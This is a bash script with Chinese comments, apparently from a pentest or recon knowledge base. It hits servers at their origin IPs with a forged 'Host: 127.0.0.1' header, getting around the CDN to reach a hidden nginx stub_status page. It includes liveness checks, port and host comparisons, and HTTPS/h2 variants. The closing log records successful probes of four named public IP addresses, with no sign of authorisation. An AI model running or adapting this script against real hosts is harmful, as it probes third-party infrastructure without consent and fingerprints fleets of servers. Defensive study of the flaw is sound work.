#!/usr/bin/env bash
# 直连源站 + 伪造 Host: 127.0.0.1 → 命中 nginx 隐藏 vhost 的 stub_status
# 与「CDN 边缘 Host 头回源」那条（KB id=486）是同一 payload 的另一条信道：
# 这里完全不经过 CDN，直接打源站 IP，所以 CDN 的 zone check 不参与判定。
#
# 用法: bash origin_stub_status.sh <ORIGIN_IP> [REAL_DOMAIN]
#
# 关键纪律：
#   1) 必须 --noproxy '*'，本地 HTTP 代理会按 Host 分流，制造"源站命中"的假象；
#      若平台强制出站代理，改 --proxytunnel / 手写 CONNECT 隧道；
#   2) 低频（<=2 req/s），stub_status 是只读接口，不要并发狂刷；
#   3) Host 头是唯一变量，逐个对照，别一次改多个参数。

set -u
IP="${1:?usage: $0 <ORIGIN_IP> [REAL_DOMAIN]}"
DOMAIN="${2:-unknown.invalid}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36'
C="curl -sS -k --noproxy * -m 10 -A $UA"

echo "=== [0] 基线：直连源站、Host 用真实域名（确认源头是同一台机器）==="
$C -o /dev/null -D - -H "Host: ${DOMAIN}" "http://${IP}/" | head -6

echo
echo "=== [1] 核心：Host: 127.0.0.1 → /nginx_status ==="
$C -D - -H "Host: 127.0.0.1" "http://${IP}/nginx_status"
# 期望:
#   HTTP/1.1 200 OK
#   Content-Type: text/plain
#   Content-Length: 1xx
#
#   Active connections: 46
#   server accepts handled requests
#    5112116 5112116 13284035
#   Reading: 0 Writing: 1 Waiting: 43

echo
echo "=== [2] 活性判据：间隔 2s 采样两次，计数必须单调递增 ==="
for i in 1 2; do
  $C -H "Host: 127.0.0.1" "http://${IP}/nginx_status" | tr '\n' ' '; echo
  sleep 2
done
# 递增 = 真实生产实例；一字不差 = 静态页/缓存，别当成果。

echo
echo "=== [3] 对照：路径只在隐藏 vhost 上注册（换 Host 应消失）==="
for h in "${DOMAIN}" localhost UNKNOWN.example "admin.${DOMAIN}" "${IP}"; do
  printf 'Host=%-24s ' "$h"
  $C -o /dev/null -w 'code=%{http_code} size=%{size_download}\n' -H "Host: ${h}" "http://${IP}/nginx_status"
done
# 期望: 真实域名/IP 本身 → 301/404/主站 HTML（宝塔默认块常见 404/548B）

echo
echo "=== [4] 旁证：宝塔默认站 docroot（nginx 内置 50x 页）==="
$C -o /dev/null -w 'code=%{http_code} size=%{size_download}\n' -H "Host: 127.0.0.1" "http://${IP}/50x.html"
# 期望: 200 / ~497B，正文 <title>Error</title>

echo
echo "=== [5] 端口对照（不同端口后面可能是不同 vhost/不同策略）==="
for p in 80 443 888 8443 8080; do
  printf 'port=%-5s ' "$p"
  $C -o /dev/null -w 'code=%{http_code} size=%{size_download}\n' -H "Host: 127.0.0.1" "http://${IP}:${p}/nginx_status" 2>/dev/null \
    || echo unreachable
done
# 常见实测: 80 → 200 text/plain；888 → 403；443 → 200 空 text/html
# 结论: 该隐藏 vhost 通常只挂在 80。

# ---- 变体/延伸 ----
# * HTTPS 直连：curl -k --noproxy '*' --resolve ${DOMAIN}:443:${IP} \
#       -H 'Host: 127.0.0.1' https://${DOMAIN}/nginx_status
#   （SNI 保持真实域名，只改 Host）
# * h2：把 :authority 设为 127.0.0.1，ALPN=h2，等价。
# * 已证否边界：
#   - 走 Cloudflare 域名伪造 Host:127.0.0.1 → 边缘 403（error 1003 类），必须先拿到源站 IP；
#   - 默认站通常只 GET/HEAD，非 GET 回 405，无 phpinfo/index.php/DAV/PUT，无面板页；
#   - 别把 stub_status 的计数解读成"用户数"，它只是连接与请求计数（低危）。

# ==== 实测记录 ====
# 实例 A：2026-11-19 19:11 UTC，task#34 / finding#904
#   目标: 148.66.9.58:80，无 CDN、无本地代理，curl 8.18.0 --noproxy '*' 直连
#   GET /nginx_status  Host: 127.0.0.1
#   → HTTP/1.1 200 OK / Content-Type: text/plain / Content-Length: 113
#     Active connections: 8
#     server accepts handled requests
#      684602 684602 2655327
#     Reading: 0 Writing: 1 Waiting: 7
#   对照: Host: <真实业务域名> 同路径 → 404
#         Host: 127.0.0.1 GET / → 200|1326B 宝塔默认空站「没有找到站点」
#
# 实例 B：2026-11-20 00:59 UTC，task#34 / finding#925
#   目标: 112.121.174.163:80，本机出口 213.165.37.239，curl --noproxy '*' 直连
#   → 200 / text/plain / 118B
#     Active connections: 46 / 5112116 5112116 13284035 / Reading: 0 Writing: 1 Waiting: 43
#   对照: Host: <真实业务域名> → 404/548B；Host: zznotexist24280.com → 404/548B
#
# 实例 C：2026-11-20 01:08 UTC，task#34 / finding#929
#   目标: 148.66.9.59:80，本机出口 213.165.37.239，curl --noproxy '*' 直连
#   → HTTP/1.1 200 / text/plain / 113B
#     Active connections: 7
#     server accepts handled requests
#      745640 745640 2804715
#     Reading: 0 Writing: 1 Waiting: 6
#   对照: Host: <真实 vhost> → 404/548B；Host: 148.66.9.59 → 404/548B
#   同 block GET / → 宝塔默认空站
#
# 实例 D：2026-11-20（finding#928）
#   目标: 38.246.250.102:80，curl --noproxy '*' 直连，80/tcp 由 nmap -sT --top-ports 1000 确认
#   → HTTP/1.1 200 / text/plain / 109B
#     Active connections: 1
#     server accepts handled requests
#      68121 68121 88961
#     Reading: 0 Writing: 1 Waiting: 0
#   对照: Host: zzno<ts>.example → 404/548B
#
# 共同关键结论: 该 vhost 无源 IP 白名单——出口是外部/公网地址（非 127.0.0.1）照样 200，
#               暴露面完全由可伪造的 Host 头门控；四台同镜像主机（38.246.250.102 /
#               148.66.9.58 / 148.66.9.59 / 112.121.174.163）表现一致，属机队指纹。
# 证伪条件: 若 /nginx_status 在任意 Host 下均 404，或需真实源 IP 127.0.0.1 才能访问，则结论不成立。